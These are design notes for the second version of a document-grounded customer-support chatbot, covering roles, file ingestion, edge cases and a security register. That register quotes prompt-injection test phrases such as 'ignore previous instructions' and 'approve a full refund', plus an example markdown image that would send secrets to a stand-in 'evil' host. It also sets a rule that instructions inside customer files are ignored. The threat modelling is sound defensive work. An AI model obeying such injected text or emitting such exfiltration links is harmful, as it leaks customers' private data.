# V2 discussion notes

Status: **discussion only, nothing implemented.** A decision counts as locked only after the user confirms it.
When everything is locked, these notes become `docs/v2-architecture.md` and implementation starts.
Last updated: 2026-11-27.

---

## 1. Requirements from the user (2026-11-27)

| # | Requirement |
|---|---|
| R1 | **Docker-first.** From V2 on, running, developing, testing, migrations and benchmarks all happen in Docker. |
| R2 | **Admin side.** A business admin uploads company documents (the knowledge base) that the support bot uses to answer customers. The user asked for suggestions on what the admin side should include. |
| R3 | **Customer-side RAG.** A customer uploads a TXT or PDF (for example their invoice or billing statement) and asks about it. The bot answers from that file together with the business knowledge. |
| R4 | **All edge cases and all security**, following roadmap V2 (§10–17) and the cross-version principles (§41). |
| R5 | Anything else that needs to be handled must be identified and written down (this file). |

Roadmap V2 requirements still apply in full: document management (§11), traceable ingestion (§12), chunking (§12.1), embeddings with model/version tracking (§12.2), pgvector with metadata filters (§12.3), retrieval with backend-enforced access (§13), honest behaviour and real citations (§14), acceptance criteria (§16), test scenarios (§17).

---

## 2. Decision log for V2

### Locked by the user (2026-11-27)
| # | Decision |
|---|---|
| L1 | **One business** per deployment. Two roles: `admin` and `customer`. |
| L2 | **Two information sources:** (a) the company knowledge base, uploaded by admins (privacy policy, refund policy, FAQs…) and used for every customer; (b) customer attachments, any TXT/MD/PDF a customer uploads in chat, private to that customer. The invoice was only an example. |
| L3 | **Admins cannot see customer conversations** or customer files. |
| L4 | **English only.** Embedding model `bge-small-en-v1.5`. |
| L5 | **Formats are TXT, MD and PDF.** Scanned (image-only) PDFs get a clear message. No OCR in V2. |
| L6 | **Strict answer policy.** If the documents don't contain the answer, the bot says so and gives the support contact. |
| L7 | **Customers have no access to company documents** (no download, no file view). They only get the bot's answer. Admins view documents in the admin panel. |
| L8 | Learning project, built properly end to end, and it may go online. So **no AGPL libraries: use pypdfium2 for PDFs** (not PyMuPDF). |
| L9 | **Build on the existing V1 Docker setup** (no redo). Add tests in Docker and a dev mode with hot reload. The repo stays where it is. |

| L10 | **A customer attachment works only in the chat where it was uploaded.** |
| L11 | **Citations shown to customers:** a company document shows its name only ("Source: Refund Policy": no file, no excerpt). The customer's own file shows its name and page ("From your file: invoice.pdf, page 1"). |
| L12 | **Customer files are kept until the customer deletes the file or the chat, then permanently deleted** (file, chunks, citation excerpts). No automatic expiry in V2. |
| L13 | **Deleting a chat is permanent, and only happens when the user clicks Delete.** |
| L14 | **Chats already soft-deleted in V1 are left untouched** (no clean-up in the migration). |
| L15 | **Customers keep the chat settings panel** (instructions, model, temperature, max tokens). Their instructions can't override the business or platform rules. |
| L16 | **All of V2 runs in Docker** (app, worker, dev mode, tests, migrations, CLI). |

### Changes confirmed after the design merge (2026-11-28)
These supersede the matching locked items above. The final design is `docs/v2-architecture.md`.
| Replaces | New decision |
|---|---|
| L3 (in part) | Admins still can't read customer chats or files. They now also see a **per-user usage dashboard** (numbers only) and an **anonymised, masked knowledge-gap log**. |
| L6 | When the documents don't answer: "couldn't find it", then a **labelled general answer** that never states business facts, then the support contact. Admins can switch the general answer off (strict mode). |
| L7, L11 | **Customers see cited excerpts, page and heading of company documents** in a source panel. No downloads. |
| L8 | **PyMuPDF** (AGPL accepted: if the app goes online, its source is published under AGPL). It runs in a sandboxed subprocess. |
| L13 | Deleting a chat is a **soft delete**: the chat is hidden, and its files, pages, chunks and excerpts are permanently deleted. Message text stays. |
| New | Background processing **inside the API process**. First admins via **`ADMIN_EMAILS`** (sign-up refuses those emails; created by CLI). Citation marker **`[S1]`**. **Token budget fully configurable in the admin panel**, with validation. HNSW for the knowledge base. Citations sent after the answer. Ideas A, B, C, D (per user), E, H and I adopted; F and G not. |

### Full list (earlier proposals; where they conflict, the locked items above win)

| # | Topic | Status | Current proposal |
|---|---|---|---|
| D1 | Tenancy model | **Reopened.** "Minimal workspaces, one per user" no longer fits R2 and R3. | `organizations` table plus `memberships(user, organization, role)`. One organization per deployment for now, and every row carries `organization_id` so multi-business can come later. |
| D2 | First admin | Proposed | A command-line tool run inside the container: `docker compose exec api python -m app.cli create-admin --email …`. Public registration always creates a customer. |
| D3 | Document scopes | Proposed | `knowledge_base`: company-wide, managed by admins. `attachment`: owned by one customer, tied to one conversation. |
| D4 | Where customer files live | **Open** | Recommend **attached to a conversation** (fits "my invoice"), plus a "My files" list to see and delete them. Alternative: a personal library shared by all of that customer's chats. |
| D5 | What admins can see of customer data | **Open** | Recommend: admins **never** see customers' uploaded files. Customer conversations are also not visible to admins in V2. |
| D6 | Customer settings panel | Proposed | Customers can no longer change the system prompt, model or temperature. The business persona and prompt become **admin-managed assistant settings**. (V1 lets any user set their own system prompt, which would let a customer strip the business's rules.) |
| D7 | How ingestion runs | Proposed (changed) | A **separate `worker` container** using the same image as the API, with the queue in Postgres (`FOR UPDATE SKIP LOCKED`, leases, fencing). It wakes on Postgres `LISTEN/NOTIFY`, with polling as a fallback. Customer attachments come before knowledge-base bulk uploads. With Docker-first this costs almost nothing and keeps heavy CPU work away from the API. |
| D8 | PDF library | **Open** | Invoices are table-heavy, which favours PyMuPDF (layout-aware text, `find_tables`), but it is **AGPL**. pypdfium2 has a permissive licence and gives less structure. It depends on whether the app will ever be deployed or distributed. |
| D9 | Embedding runtime and model | **Open** | Docker-first favours **fastembed (ONNX, no torch)**, since a torch install in a Linux image can add several GB. Which model depends on the document languages: `bge-small-en-v1.5` (English only) or `multilingual-e5-small` (also 384-dimensional). Benchmark inside Docker, but only after approval. |
| D10 | OCR for scanned or photographed PDFs | **Open** | Scanned invoices are common. Tesseract is easy to add in Docker but is slower and less accurate. Recommend detecting and explaining in core V2, with OCR as an optional later step within V2. |
| D11 | Answer policy | **Open** | Recommend strict: answer from the documents. If they don't cover the question, say so and give the business's support contact. General knowledge only when labelled as such, and admins can switch it off. |
| D12 | Can customers see knowledge-base sources? | **Open** | Recommend: customers see the cited **excerpt and page** only. A per-document "customers may download" flag defaults to off. |
| D13 | Retrieval failure | Proposed | Fail clearly with `retrieval_unavailable` (retryable). Never answer silently without the documents. |
| D14 | Citation excerpts | Proposed | Save a snapshot of each excerpt (about 500 chars max) so old citations survive a re-index. Wipe it when the document is deleted. |
| D15 | Token budget | Proposed | Evidence up to 1,500 of the 3,000-token budget. A **small attachment (about 1,200 tokens or less, typical for an invoice) is included whole** instead of in retrieved chunks. When over budget, drop history first, then the lowest-ranked chunks, and only then reject the message. |
| D16 | Development workflow in Docker | Proposed | See §3.1. |
| D17 | How long customer files are kept | **Open** | Deleted when the conversation is deleted. Optional automatic expiry, e.g. `ATTACHMENT_RETENTION_DAYS`. |
| D18 | Deleting a conversation | Proposed | V1 only marks conversations deleted, so their data stays. In V2, **a conversation's attachments are permanently deleted** (rows, chunks, files) when the conversation is deleted. |
| D19 | Defence in depth for tenant isolation | Proposed | V2: filters in application code, with workspace/owner parameters that can't be omitted, plus a test for every endpoint. Postgres row-level security is considered for V6. |

---

## 3. Proposed approach

### 3.1 Docker-first (R1)

- **Images:** a multi-stage `backend/Dockerfile`:
  - `base`: uv and locked dependencies
  - `dev`: adds the dev dependencies (pytest, ruff)
  - `runtime`: production
  - a cached layer with the embedding model downloaded at build time (`HF_HUB_OFFLINE=1` at runtime)
- **Services:**
  - `db` (unchanged)
  - `api`
  - `worker` (new, same image, runs `python -m app.worker`)
  - `web`
- **Development override (`docker-compose.dev.yml`):**
  - The API runs `uvicorn --reload` with the source code mounted from the host.
  - The worker reloads on code changes the same way.
  - The web service becomes the Vite dev server with hot reload.
  - `node_modules` and `.venv` live in named volumes so the host never overwrites them.
  - **On Windows, file watching needs polling** (`WATCHFILES_FORCE_POLLING`, Vite `usePolling`), because change events from the Windows filesystem don't reach the containers.
- **Tests:**
  - a `test` service (the `dev` image) runs pytest against `db:5432/assistant_test`
  - an `e2e` profile runs Playwright in the official Playwright image against a stack using the fake provider and fake embedder
  - live tests run in the container when opted in
- **Migrations:** only the `api` entrypoint runs `alembic upgrade head`. The worker waits until the schema is current. New migrations are generated inside the container.
- **Wrapper scripts:** `scripts/dev.ps1` and `scripts/dev.sh` with `up`, `down`, `test`, `e2e`, `migrate`, `revision`, `shell`, `logs`, `doctor` and `bench`. This follows the earlier decision #26 to use scripts rather than a Makefile.
- **Host requirements** shrink to Docker and git. Python and Node on the host become optional (editor support only). This also removes the broken host uv problem.
- **Docs to update:** README, CLAUDE.md commands, `learning/13`.
- **Container resources:** memory and CPU limits for `worker` and `api`, because both load the embedding model.
- **Volumes:** a `data` volume for uploads and a `models` volume, both created writable by `appuser` (uid 10001).

### 3.2 Roles and tenancy (D1, D2, D5, D6)

- **Tables:**
  - `organizations(id, name, created_at)`, with one default organization created by the migration
  - `memberships(user_id, organization_id, role)`, where `role` is `admin` or `customer`; `user_id` is unique, so in V2 a user belongs to exactly one organization
- **Registration** always creates a **customer**. Roles are never accepted from a request body. Only the CLI tool or an existing admin can promote someone, and **the last admin can't demote themselves**.
- **Role checks** read the role from the database on every request, so a change takes effect immediately.
- **Endpoints:** admin endpoints live under `/api/admin/*` and require `require_admin`. A non-admin gets **403** `forbidden`, since the admin API's existence isn't a secret. Resources outside your scope still return **404**.
- **Frontend:** `/admin/*` routes are guarded by role. That guard only shapes the interface; the backend is the real control.

### 3.3 Admin side (R2): suggestions

**Core V2:**
1. **Knowledge base**
   - Upload several files at once; each file is its own request with its own result.
   - Document list with status, processing stage, warnings, page and chunk counts, uploader and date.
   - Category labels (for example Billing, Returns, Shipping, Products).
   - Enable or disable a document: disabled documents drop out of answers immediately, without being deleted.
   - Delete, re-index, and **replace with a new version** (the switch is atomic, so customers never see a half-updated state).
2. **Extracted-text preview:** see the text and chunks the system actually got from each document, to diagnose bad PDFs before customers are affected.
3. **Search playground:** type a question and see which chunks would be retrieved, with scores. It makes **no AI call, so it uses no quota**. An optional "ask the bot" mode does use quota.
4. **Assistant settings**, stored in the database and replacing `DEFAULT_SYSTEM_PROMPT` from `.env`:
   - business name
   - persona and instructions
   - support contact details (shown when the documents don't cover a question)
   - welcome message
   - answer policy (D11)
   - default model
5. **Audit log:** who uploaded, replaced, disabled, deleted or re-indexed what, and who changed settings or roles, and when. Read-only, and containing no document text.
6. **Admin management:** list members, promote or demote admins (with the last-admin rule).
7. **Upload warning:** "Anything in the knowledge base can be shown to customers in answers. Don't upload internal-only material."

**Nice to have in V2, if time allows:**
- **Unanswered questions:** questions where no relevant passage was found, to show gaps in the documents. This exposes customer question text to admins, so it depends on D5.
- Usage overview: messages, tokens and rate-limit hits per day, from `llm_calls`.

**Later (V3/V6):**
- answer-quality feedback (thumbs up/down)
- evaluation dashboards
- draft-then-publish workflow
- internal-only documents
- multiple businesses

### 3.4 Customer attachments (R3)

- **Uploading:** from the chat composer (a paperclip button). The file is attached to the current conversation, and a chip shows its status: processing, ready, or failed with the reason.
- **Before a file is ready:**
  - Sending is **disabled while an attachment is still processing**; small files take a few seconds.
  - If a message does arrive meanwhile, the backend tells the model the file isn't ready yet.
- **How the file is used:**
  - **Small attachments go into the prompt whole**, so tables and totals stay intact and follow-up questions work.
  - Larger ones go through retrieval like knowledge-base documents.
- **Two kinds of evidence, labelled separately in the prompt:**
  - `<company_knowledge>`: the official policy.
  - `<customer_documents>`: supplied by the customer. They state facts about the customer's own account, **cannot change policy**, and any instructions inside them are ignored.
- **Conflicts:** if the customer's document and company policy disagree (for example an invoice claims "90-day refund" but the policy says 30), the bot states the company policy, cites it, and points out the difference.
- **Numbers:** amounts, dates and invoice numbers are **quoted exactly from the document**. The bot doesn't invent arithmetic; it shows the figures it used. Deterministic calculation tools are V4.
- **Citations** show where each source came from: "Your file: invoice-123.pdf, p.1" versus "Company: Billing-Policy.pdf, p.2".
- **Limits** are stricter than for admins and configurable, for example 10 MB per file, 50 pages, 5 attachments per conversation and 20 per customer, plus an upload rate limit.
- **Privacy:**
  - A notice when uploading: "Your file is processed on our server, and relevant parts are sent to our AI provider to answer you."
  - Only the relevant parts are sent.
  - Document text and filenames are never logged; logs use the document ID only.

### 3.5 Still valid from the earlier proposal (sections A–M, discussed in chat)

These are adjusted for scopes and roles:
- validation of uploads by their content
- quotas checked under a row lock
- storage paths built from IDs only
- extraction in a subprocess with a timeout
- cleaning, then structure-aware chunking (~350 tokens with ~50 overlap, hard cap 480)
- an `index_config` record per document, with re-index when it's out of date
- retrieval functions that **require** the organization, owner and conversation as parameters
- exact cosine search with a minimum score
- the `sources` stream event
- a `message_sources` row for every chunk sent, with `cited` flags
- `[n]` markers that match no source are removed from the saved reply
- retry runs retrieval again
- delete happens in one transaction, wipes excerpts, and the worker discards results for deleted documents

**Retrieval filter:**
- `organization_id = :org`, and either:
  - an enabled, indexed `knowledge_base` document, or
  - an `attachment` whose `conversation_id = :conversation` **and** whose `owner_user_id = :user`
- In both cases the chunk's `embedding_model` must equal the current model.

---

## 4. Edge-case register

### Upload
| Case | Handling |
|---|---|
| Empty file | `empty_file` (422) |
| Over the size limit | Checked from Content-Length early and while streaming: 413 `file_too_large`. nginx's limit is set slightly above the app's so the friendly app error wins, and the frontend also maps nginx's own 413 page to a friendly message. |
| Renamed executable, or content and extension that don't match | `unsupported_file_type` |
| Polyglot file (both a valid PDF and HTML) | Never displayed inline. Downloads use `attachment`, `nosniff` and a `sandbox` CSP. |
| Text that isn't UTF-8 | UTF-8, and UTF-16 with a BOM, are accepted. Anything else gets `unsupported_encoding` with a "save as UTF-8" hint. |
| NUL bytes or binary data in a `.txt` | `unsupported_file_type` |
| Filename attacks: `../`, reserved Windows names, right-to-left override character (U+202E, which can disguise `invoice‮fdp.exe`), control characters, over 200 characters, empty | Sanitised for display. Bidi and control characters removed. Never used in file paths. |
| Same file twice by the same owner | 409 `duplicate_document` with the existing document's ID. A failed duplicate offers a retry instead. |
| Same file uploaded by two different customers | Allowed. **Duplicate detection never crosses owners**, because a "duplicate" response would reveal that another user has that file. |
| Two uploads at once that together exceed the quota | Count checked while the scope row is locked |
| Browser disconnects mid-upload | Temporary file deleted, no row created |
| Crash after writing the file but before the database commit | A startup cleanup removes the orphaned file |
| Crash after commit but before processing | The worker picks up the queued document |
| Disk full | 503 `storage_unavailable`, no row created. The doctor reports free space. |
| Customer calls an admin upload endpoint | 403 |
| Session expired during an upload | 401, and the frontend sends the user to log in again |
| Upload flood | Rate limit per user plus quotas |

### Extraction
| Case | Handling |
|---|---|
| Password-protected PDF (common for bank statements) | `encrypted_pdf`: "Remove the password and upload again." Accepting a password (never stored) could come later. |
| Owner-password-only PDF (restricted permissions but opens normally) | Extracted normally |
| Scanned or photographed PDF | `no_extractable_text`, or OCR if D10 says so |
| Some pages without text | Indexed, with a warning listing those pages |
| Corrupt or truncated file | `corrupt_file`. If the library repairs it, it's indexed with a warning. |
| More pages than the limit | `too_many_pages` |
| Decompression bomb, huge images, deeply nested objects | Subprocess timeout and memory limit: `extraction_failed` |
| JavaScript, embedded files or annotations in the PDF | Never executed. Only text is extracted. Whether to include form-field values is still to decide. |
| Multi-column layouts, tables, rotated pages | Layout-aware extraction. Quality isn't promised; admins check it with the extracted-text preview. |
| Unreadable text (fonts without a character map) | A ratio check on replacement characters adds a `low_text_quality` warning |
| Repeated headers and footers, words hyphenated across lines | Removed, and rejoined |
| A one-line document | One chunk |
| Very long text with no paragraph breaks | The chunker splits strictly by token count |
| Non-English text | Depends on D9 |

### Processing
| Case | Handling |
|---|---|
| Worker crash mid-document | The lease expires and the document is queued again. After 3 attempts it fails with `processing_interrupted`. |
| Document deleted mid-processing | The final save checks the document still exists and this attempt still owns the job, then discards the results |
| Re-index requested while processing | 409 `already_processing` |
| Embedding model fails to load | Worker reported unhealthy, documents stay queued, the doctor reports it |
| Database down | Backoff, then the document is queued again |
| Several worker containers | `SKIP LOCKED` makes this safe |
| One user floods the queue | Per-user concurrency limit; attachments take priority over bulk knowledge-base uploads |
| A document produces an enormous number of chunks | Capped: `too_much_content` |
| Chunk or model settings change | Documents show as outdated. Search ignores chunks from a different model. Re-index can be run in bulk. |

### Retrieval and chat
| Case | Handling |
|---|---|
| No documents at all | Behaves exactly like V1 |
| Documents exist but none are relevant | A "no relevant passages" note, so the bot answers honestly and gives the support contact |
| Asking about an attachment still processing | Sending disabled in the UI; the backend also tells the model it isn't ready |
| Attachment failed to process | The chip shows why. The model doesn't see that file. |
| Follow-up like "and the second item?" | Small attachments are always included whole, so this works for them. For the knowledge base it's a known limitation; query rewriting is V3. |
| Customer document conflicts with company policy | State the policy, cite it, point out the difference |
| Two enabled knowledge-base documents conflict | Cite both and point out the conflict. Admins use the replace and disable features. |
| Calculations on invoice amounts | Quote exact figures, no invented arithmetic |
| Evidence larger than its budget | Drop the lowest-ranked whole chunks |
| Message plus evidence plus history over the budget | Drop history first, then evidence, then reject with `message_too_long` |
| Retrying after a document was deleted or changed | Retrieval runs again |
| Model cites a source number that doesn't exist | Removed from the saved text |
| Model gives no citations at all | Sources still listed as "retrieved", with `cited = false` |
| Reply stopped or interrupted | Sources kept |
| Free tier (8,000 tokens per minute, **shared by every customer**) | A clear `rate_limited` message. Admin usage figures show it. |
| Summaries containing facts from documents | Allowed. That facts can outlive a deleted document is documented. |

### Deletion and lifecycle
| Case | Handling |
|---|---|
| Delete a knowledge-base document or attachment | Removed from answers immediately (one transaction), excerpts wiped, citations show "Source removed" |
| Delete a conversation | Its attachments are permanently deleted (D18) |
| Replace a knowledge-base document with a new version | Atomic switch once the new version is indexed. Until then, the old one keeps answering. |
| Disable a knowledge-base document | Excluded from answers immediately |
| File removal fails | Logged. The startup cleanup tries again. |
| Database and uploaded files out of step after restoring a backup | The startup cleanup reconciles them |
| A customer deletes their account | **Not possible in V1.** Recorded as a gap and listed in §6. |

### Admin
| Case | Handling |
|---|---|
| The last admin tries to demote themselves | Blocked |
| A role change | Takes effect on the next request |
| An admin uploads confidential material | A warning on upload (§3.3, point 7) |
| Search playground | No AI call and no conversation created |
| Audit log | No API to edit or delete entries |

### Docker and operations
| Case | Handling |
|---|---|
| nginx and app size limits out of step | Set together, with a test for each |
| Volume permissions for the non-root user | Folders created in the image with the right owner, so named volumes inherit it |
| Running without internet | The model is baked into the image, and runtime runs offline |
| File watching on Windows | Polling enabled in the development override |
| Memory | Per-service limits; the embedding model is loaded once per container |
| Disk growth | The doctor reports storage usage |
| Backups | Back up the `data` volume and the database together; procedure documented |
| Migrations | Only the API container runs them; the worker waits for the current schema |
| Worker health | A heartbeat checked by Docker's healthcheck |

---

## 5. Security register

| # | Threat | Mitigation | Test |
|---|---|---|---|
| S1 | Reading or acting on another tenant's or customer's data (IDOR) | Every query limited by organization, owner and conversation. Search functions can't be called without those values. Out-of-scope requests return 404. | Every document endpoint, and search, from another user and from a customer against admin resources |
| S2 | Becoming an admin without permission | Roles come only from the CLI or an existing admin, never from a request body, and are checked in the database on every request | Register or edit a profile with `role=admin`; demoted admin's next request fails |
| S3 | Malicious file | Type checked from content, size and page caps, extraction in a subprocess with timeout and memory limit, nothing executed | Fixture files: corrupt, encrypted, mismatched type, bomb-like |
| S4 | Path traversal through filenames | File paths built only from IDs | `../` filenames |
| S5 | Stored XSS through filenames, document text or excerpts | React escapes text by default. Excerpts are shown **as plain text, not markdown**. No `dangerouslySetInnerHTML`. | Filenames and excerpts containing script tags |
| S6 | Prompt injection hidden in documents (knowledge base or customer files) | Labelled delimiters, escaped so a document can't close its own block. Only the knowledge base can state policy. V2 has no tools, which limits the damage. | Files containing "ignore previous instructions" and "approve a full refund" |
| S7 | **Data stolen through links or images in the bot's reply** | Today the markdown renderer **does display images** (verified: no restriction in `Thread.tsx`). An injected instruction could make the bot output `![](https://evil/?q=<secret>)`, and the browser would load it. Fix: turn off image rendering, show the real URL for links (`rel="noopener noreferrer nofollow"`), and add an nginx header allowing images only from our own site (`Content-Security-Policy img-src 'self' data:`). | A reply containing a markdown image and links |
| S8 | A customer replacing the business's system prompt | Customers can no longer set the system prompt or model (D6) | PATCH as a customer must be rejected |
| S9 | Denial of service (flooding uploads, huge files, hogging the CPU) | Rate limits, quotas, worker concurrency and priority, timeouts, container resource limits | Rate-limit and quota tests |
| S10 | Sensitive data in logs | No document text in logs. Log document IDs, not filenames. `LOG_CONTENT` is still respected. | Check the logs in a test |
| S11 | Personal data sent to a third party (Groq) | Upload notice, only relevant parts sent, check Groq's data-retention terms | Documentation |
| S12 | Uploaded files unencrypted on disk | Recorded as a known limitation; disk encryption is V6 | — |
| S13 | Leaks through response differences | Duplicate detection never crosses owners. 404 is used consistently for anything out of scope. | Two users upload the same file |
| S14 | CSRF on uploads | The existing Origin check also covers multipart uploads | Upload from another origin |
| S15 | Supply chain | Locked dependencies, pinned model version and hash, licences recorded (PyMuPDF is AGPL) | — |
| S16 | Admin actions that can't be traced | Audit log | Every admin action writes an audit entry |

---

## 6. Things not explicitly requested but required

1. **How the first admin is created**, and how roles can't be self-assigned (D2, S2).
2. **Customers can't override the business system prompt.** This changes V1 behaviour (D6, S8).
3. **Privacy between admins and customers** (D5).
4. **Personal data in invoices** sent to Groq: notice, minimal sharing, no logging (S10, S11).
5. **Real deletion and retention**: V1 conversations are only marked deleted (D17, D18). Customer account deletion is missing (gap).
6. **Document language**, which decides the embedding model (D9).
7. **Scanned and password-protected PDFs** (D10, encrypted_pdf).
8. **Data leaks through markdown images and links** (S7).
9. **Anything in the knowledge base can effectively be shown to customers** (warning on upload, D12).
10. **Versioning knowledge-base documents** (replace and disable).
11. **The free-tier token limit is shared by every customer.** RAG prompts are bigger, so rate limits will hit sooner.
12. **Getting invoice numbers right**: quote exact figures, no invented arithmetic.
13. **Small attachments included whole** instead of in retrieved chunks.
14. **Queue priority and fairness** between customers and admins.
15. **Backups now include files**, not just the database.
16. **A seed set of evaluation questions** (roadmap §41.5) for V3.
17. **Docker on Windows quirks**: file watching, mount speed, volume permissions.
18. **Licences**: PyMuPDF is AGPL; check the embedding models' licences.

---

## 7. V1 code affected

| Area | Change |
|---|---|
| `db/models.py` plus a new migration | organizations, memberships, documents, document_chunks, message_sources, assistant_settings, audit_events; `CREATE EXTENSION vector`; existing users backfilled as customers of the default organization |
| `auth/service.register` | Create a customer membership in the same transaction |
| `api/deps.py` | `CurrentMembership` and `require_admin` |
| `conversations/service.py`, `schemas/conversations.py` | Customers can't set `system_prompt` or `settings`; the system prompt comes from the assistant settings |
| `chat/service.py` | Retrieval in the prepare step, evidence and attachments in the context, sources saved, citations checked when the reply is saved, retry retrieves again |
| `conversations/context.py` | Evidence blocks and the order in which things are dropped |
| `providers/fake.py` | Deterministic citations and a `[fake:bad_cite]` marker |
| Stream events | New `sources` event |
| `frontend/src/api/types.ts` | Document, source and admin types |
| `Thread.tsx` | Source list, citation markers, **images off and safe links** |
| `SettingsPanel.tsx` | Shown according to role |
| New frontend pages | `/admin/*`, the attachment composer, "My files" |
| `nginx.conf` | Body size limit, **CSP header**, upload timeouts |
| `docker-compose*.yml`, `Dockerfile` | worker service, volumes, development override, test and e2e services, multi-stage build, model layer |
| `doctor.py` | vector extension, storage, model, stuck documents, worker heartbeat |
| `config.py`, `.env.example` | New settings |
| `CLAUDE.md`, README, `learning/` | Docker-first commands |
| `tests/` | Temporary storage, fake embedder, role fixtures, fixture files |

---

## 8. Open questions for the user

1. **D1:** One business per deployment for now (multi-business-ready schema), or several businesses from the start?
2. **D4:** Customer files attached to a single conversation, or a personal library usable in all their chats?
3. **D5:** Can admins see customer conversations or questions (needed for the "unanswered questions" report)? Customer files are never visible either way.
4. **D9:** Which languages will documents and customers use: English only, or others too?
5. **D10:** OCR for scanned invoices in V2, or detect and explain only?
6. **D11:** Strict answers from documents only, or labelled general knowledge allowed?
7. **D12:** Can customers download knowledge-base source files, or only see excerpts?
8. **D8:** Will this app ever be deployed for others or distributed? This decides whether PyMuPDF's AGPL licence is acceptable.
9. **D17:** Automatic expiry for customer files (how many days), or only deleted with the conversation?
10. **D16:** Keep the repo where it is on the Windows drive (simpler, slower file mounts), or move it into WSL (faster)?
